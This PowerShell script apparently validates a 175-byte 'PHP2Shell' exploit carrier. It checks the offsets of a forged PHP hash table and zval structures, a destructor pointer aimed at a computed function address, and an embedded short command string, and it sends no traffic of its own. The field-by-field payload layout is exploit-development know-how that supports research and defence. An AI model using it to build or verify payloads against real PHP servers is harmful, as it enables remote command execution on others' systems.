# verify_layout.ps1 -- static validator for the 175-byte PHP2Shell carrier.
# Checks every field the exploit chain dereferences. No target traffic.
param(
  [string]$File = "$PSScriptRoot\..\evidence\carrier-175B.bin",
  [string]$Base = "0x72B50000"
)
$ErrorActionPreference = 'Stop'
$b = [IO.File]::ReadAllBytes((Resolve-Path $File))
$fail = New-Object System.Collections.Generic.List[string]
function U32([int]$o) { [BitConverter]::ToUInt32($b, $o) }
function Want([string]$name, [long]$got, [long]$exp) {
  $mask = [int64]4294967295
  $g = $got -band $mask
  $e = $exp -band $mask
  if ($g -ne $e) { $fail.Add(("{0}=0x{1:X} expected 0x{2:X}" -f $name, $g, $e)) }
}
if ($b.Length -ne 175) { $fail.Add("length=$($b.Length) expected 175") }
$S = [uint32](U32 0xA0)
$hex = $Base -replace '^0[xX]', ''
$baseAddr = [uint32]([Convert]::ToUInt32($hex, 16))
$zif = [uint32]($baseAddr + [uint32]0x1C9050)
Want 'gc.refcount' (U32 0x00) 1
Want 'gc.type' (U32 0x04) 7
Want 'u.flags' (U32 0x08) 0x10
Want 'nTableMask' (U32 0x0C) 0xFFFFFFF8
Want 'arData' (U32 0x10) ($S + 0x30)
Want 'nNumUsed' (U32 0x14) 1
Want 'nNumOfElements' (U32 0x18) 1
Want 'nTableSize' (U32 0x1C) 8
Want 'pDestructor' (U32 0x28) $zif
Want 'num_args' (U32 0x4C) 1
Want 'arg1.value' (U32 0x60) ($S + 0x70)
Want 'arg1.type' (U32 0x68) 6
Want 'str.refcount' (U32 0x70) 1
Want 'str.type' (U32 0x74) 6
Want 'ref.refcount' (U32 0x98) 1
Want 'ref.type' (U32 0x9C) 0x0A
Want 'ref.val' (U32 0xA0) $S
Want 'ref.type_info' (U32 0xA8) 0x1407
$len = [int](U32 0x7C)
if ($len -lt 1 -or $len -gt 23) { $fail.Add("str.len=$len outside 1..23") }
$cmd = [Text.Encoding]::ASCII.GetString($b, 0x80, $len)
if ($b[0x80 + $len] -ne 0) { $fail.Add("command not NUL-terminated at 0x$(('{0:X}' -f (0x80+$len)))") }
if (($S -band 0xFFF) -ne 0x910) { $fail.Add(("S=0x{0:X8} low12=0x{1:X} expected 0x910" -f $S, ($S -band 0xFFF))) }
if ($fail.Count) {
  Write-Output ("LAYOUT_BAD file={0} len={1}" -f $File, $b.Length)
  $fail | ForEach-Object { Write-Output ("  - " + $_) }
  exit 1
}
Write-Output ("LAYOUT OK file={0} len=175 S=0x{1:X8} pDestructor=0x{2:X8} cmdLen={3}" -f $File, $S, $zif, $len)
exit 0
